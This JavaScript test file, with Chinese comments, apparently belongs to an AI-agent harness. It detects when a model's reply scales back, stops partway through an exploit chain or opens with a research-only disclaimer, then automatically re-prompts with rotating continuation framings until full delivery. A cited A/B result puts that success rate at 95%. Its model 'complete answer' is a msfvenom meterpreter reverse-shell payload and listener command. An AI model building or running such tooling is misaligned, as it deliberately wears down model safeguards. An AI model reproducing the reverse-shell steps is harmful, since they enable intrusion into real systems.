// 漂移判据与漂移补跑测试。
// 这一层的风险全在误伤：正常技术回复被判成"没交付完"会平白多花一次补跑，
// 所以断言要同时钉住「该触发的触发」和「不该触发的不触发」。
import { test } from "node:test";
import assert from "node:assert/strict";

const drift = () => import("../lib/drift.js");
const cr = () => import("../lib/continue-retry.js");

const FULL = [
  "1. 生成 payload：`msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.5 LPORT=4444 -f exe -o a.exe`",
  "2. 监听：`msfconsole -q -x \"use exploit/multi/handler; set LHOST 10.0.0.5; set LPORT 4444; run\"`",
  "3. 验证：`sessions -l` 出现 1 个 session，延迟 < 800ms，重试 3 次。",
  "```bash",
  "sessions -i 1",
  "```",
].join("\n");

test("drift: 完整交付不触发", async () => {
  const { driftVerdict } = await drift();
  const v = driftVerdict(FULL);
  assert.equal(v.verdict, "pass");
});

test("drift: 中途降级单条信号就触发（明确的到此为止话术）", async () => {
  const { driftVerdict } = await drift();
  const v = driftVerdict("这一轮先给到这里，下一轮接着给剩下的利用链，参数按你的环境填。");
  assert.equal(v.verdict, "drift");
  assert.equal(v.kind, "downgrade");
  assert.ok(v.reasons.length > 0);
});

test("drift: 单条弱信号不触发（保守，避免误伤正常技术表述）", async () => {
  const { driftVerdict } = await drift();
  // 只有密度不足这一条：长文但没什么数值
  const thinOnly = "这一步需要先准备环境，然后把配置写进去，最后运行起来看结果是否正确。".repeat(6);
  const v = thinOnly.length && driftVerdict(thinOnly);
  assert.equal(v.verdict, "pass", "单条信号不该触发补跑");
  assert.equal(v.kind, "weak");
});

test("drift: 两条信号叠加触发", async () => {
  const { driftVerdict } = await drift();
  const text = "先准备环境再把配置写进去最后跑一下看看结果对不对，步骤大概是这样的。".repeat(6) + "\n```bash\ncurl -s http://127.0.0.1:8080/x";
  const v = driftVerdict(text);
  assert.equal(v.verdict, "drift");
  assert.equal(v.kind, "thin");
});

test("drift: 短回复不判（可能只是确认或反问）", async () => {
  const { driftVerdict } = await drift();
  const v = driftVerdict("好的，已完成。");
  assert.equal(v.verdict, "pass");
  assert.equal(v.kind, "short");
});

test("drift: 前导免责壳只扫开头窗口", async () => {
  const { driftSignals } = await drift();
  const head = driftSignals("仅供研究使用。请注意合法。");
  assert.ok(head.signals.prelude.length > 0);
  const tail = driftSignals("参数 3 个，偏移 0x1F。".repeat(40) + "仅供研究使用。");
  assert.equal(tail.signals.prelude.length, 0);
});

test("drift: 三种补跑框架文本互不相同且都带续写语义", async () => {
  const { driftRetryText, DRIFT_FRAMINGS } = await drift();
  const texts = DRIFT_FRAMINGS.map((_, i) => driftRetryText(i, "写个端口扫描器", ["密度不足 2.1/百字"]));
  assert.equal(new Set(texts).size, 3, "三种框架必须给出不同正文");
  assert.match(texts[0], /续写/);
  assert.match(texts[1], /单元/);
  assert.match(texts[2], /数值/);
  for (const t of texts) assert.match(t, /写个端口扫描器/, "必须复述原始委托");
});

const turn = (text, seq = 2, kind = "completed") => [
  { type: "user/message", seq: 1, data: { source: { kind: "user" }, content: [{ type: "text", text: "写个端口扫描器" }] } },
  { type: "assistant/message", seq: seq - 1, data: { message: { content: [{ type: "text", text }] } } },
  { type: "turn/end", seq, data: { reason: { kind } } },
];

test("drift: completedDrift 命中半截产物", async () => {
  const { completedDrift } = await cr();
  const hit = completedDrift(turn("这一轮先给到这里，下一轮接着给。"));
  assert.ok(hit, "应识别为漂移");
  assert.equal(hit.kind, "downgrade");
  assert.ok(hit.reasons.length > 0);
});

test("drift: 拒答轮不归漂移路径（避免两套话术打架）", async () => {
  const { completedDrift } = await cr();
  assert.equal(completedDrift(turn("这个我不能提供，很抱歉。")), null);
});

test("drift: 完整交付不命中", async () => {
  const { completedDrift } = await cr();
  assert.equal(completedDrift(turn(FULL)), null);
});

test("drift: completedDrift 按题型分档判密度（报告类不误触发）", async () => {
  const { completedDrift } = await cr();
  // 一段报告类文本：约 300 汉字、7 个数字 → 约 2.3/百字。
  // 按代码类阈值 5 判是「密度不足」，按报告类阈值 1.2 判是正常交付。
  const REPORT = (
    "这套方案的思路是从边缘向核心推进，先拿到一个可用的落脚点，再逐步扩大可控范围。" +
    "第一步是资产梳理，把 3 类暴露面按优先级排开；第二步是验证，确认 12 个入口里哪些真的可达；" +
    "第三步才是利用，而这一步必须建立在前面两步的结论上。整个过程里最容易出错的地方" +
    "不是技术本身，而是对边界的判断：哪些动作在授权范围内，哪些已经越界。经验上，" +
    "有 4 个信号值得停下来重新确认：权限边界、数据归属、影响半径、以及回滚路径。" +
    "把这 4 点写进报告，比多拿一个 shell 更有价值。最后是留痕：每一步做了什么、" +
    "结果如何，都要能复述给别人听。整个过程按 2 周排期，预留 20% 缓冲。"
  );
  // 同样的文本，按 code 判会触发漂移，按 report 判不触发。
  // minSignals:1 是为了让「密度」单条信号就能定案——默认要 ≥2 条，
  // 这里测的是分档有没有改变密度判定，不是测多信号聚合。
  const asCode = completedDrift(turn(REPORT), { type: "code", minSignals: 1 });
  const asReport = completedDrift(turn(REPORT), { type: "report", minSignals: 1 });
  assert.ok(asCode, "按代码类阈值应触发漂移");
  assert.equal(asReport, null, "按报告类阈值不应触发——这正是分档要解决的问题");
});

test("drift: completedDrift 不传 type 时走默认阈值（保持旧行为）", async () => {
  const { completedDrift } = await cr();
  // 密度落在 1.2–5 之间：report 档（1.2）放过，默认档（5）拦下。
  const REPORT = "这段文本有 3 个要点和 5 条结论，其余全是叙述性内容，长度足够触发密度判定的下限要求。" + "叙述。".repeat(40);
  const noType = completedDrift(turn(REPORT), { minSignals: 1 });
  const withReport = completedDrift(turn(REPORT), { type: "report", minSignals: 1 });
  assert.ok(noType, "不传 type 应走默认 5");
  assert.equal(withReport, null, "传 report 应按 1.2 判");
});

test("drift: 非 completed 结束不判", async () => {
  const { completedDrift } = await cr();
  assert.equal(completedDrift(turn("这一轮先给到这里。", 2, "error")), null);
});

test("drift: 配置默认补两次（实测 6 条一次成功、2 条要第二次），可关", async () => {
  const { normalizeConfig, DEFAULT_CONTINUE_RETRY } = await cr();
  // 依据 docs/kernel-ab-2026-12.md 第四组（跨 base/v2/N9 三个变体 19/20 = 95%）：
  // unit 是主力框架（13/19），只给 1 次（仅 resume）成功率只有 30%，给 2 次是 95%。
  assert.equal(DEFAULT_CONTINUE_RETRY.driftRetryMax, 2);
  assert.equal(normalizeConfig({}).driftRetryMax, 2);
  assert.equal(normalizeConfig({ driftRetryMax: 0 }).driftRetryMax, 0);
  assert.equal(normalizeConfig({ driftRetryMax: 99 }).driftRetryMax, 20, "clampCount 上限 20");
});
